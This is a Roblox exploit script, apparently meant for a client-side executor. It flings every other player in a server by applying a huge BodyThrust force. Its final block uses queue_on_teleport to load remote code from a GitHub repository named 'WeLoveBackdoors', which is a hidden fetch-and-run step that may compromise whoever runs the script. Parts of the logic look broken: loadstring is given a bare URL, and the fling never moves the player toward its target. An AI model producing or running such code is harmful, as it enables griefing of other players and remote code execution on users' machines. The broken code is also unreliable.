local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local TeleportService = game:GetService("TeleportService")

local lp = Players.LocalPlayer
local Rejoining = false
local Active = {}

local function unanchorCharacter(Character)
    if not Character then
        return
    end

    for _, Part in ipairs(Character:GetDescendants()) do
        if Part:IsA("BasePart") and Part.Anchored then
            Part.Anchored = false
        end
    end
end

local function unfreezeCharacter(Character)
    if not Character then
        return
    end

    local Humanoid = Character:FindFirstChildOfClass("Humanoid")
    local Root = Character:FindFirstChild("HumanoidRootPart")

    if Humanoid then
        Humanoid.WalkSpeed = 16
        Humanoid.JumpPower = 50
        Humanoid.AutoRotate = true
        Humanoid.PlatformStand = false
        Humanoid.Sit = false
    end

    if Root then
        Root.Anchored = false
    end
end

local function fling(Target)
    if not Target or not Target.Character then
        return
    end

    if Target == lp or Active[Target] then
        return
    end

    Active[Target] = true

    task.spawn(function()
        local Character = lp.Character
        local Root = Character and Character:FindFirstChild("HumanoidRootPart")

        local TargetCharacter = Target.Character
        local TargetRoot = TargetCharacter and TargetCharacter:FindFirstChild("HumanoidRootPart")

        if not Root or not TargetRoot then
            Active[Target] = nil
            return
        end

        local Thrust = Instance.new("BodyThrust")
        Thrust.Parent = Root
        Thrust.Force = Vector3.new(9999, 9999, 9999)
        Thrust.Name = "YeetForce"

        while Target.Parent == Players and Target.Character == TargetCharacter do
            if not TargetCharacter:FindFirstChild("Head") then
                break
            end

            unanchorCharacter(Character)
            unfreezeCharacter(Character)

            RunService.Heartbeat:Wait()
        end

        Thrust:Destroy()
        Active[Target] = nil
    end)
end

local function flingEveryone()
    for _, Target in ipairs(Players:GetPlayers()) do
        if Target ~= lp then
            fling(Target)
        end
    end
end

Players.PlayerAdded:Connect(function(Target)
    fling(Target)
end)

flingEveryone()

RunService.Heartbeat:Connect(function()
    if Rejoining then
        return
    end

    local Character = lp.Character
    local Root = Character and Character:FindFirstChild("HumanoidRootPart")

    if Root and Root.CollisionGroup == "NoClip" then
        Rejoining = true
        queue_on_teleport([[loadstring("https://raw.githubusercontent.com/WeLoveBackdoors/yes/refs/heads/main/kys.lua")]])
    end
end)
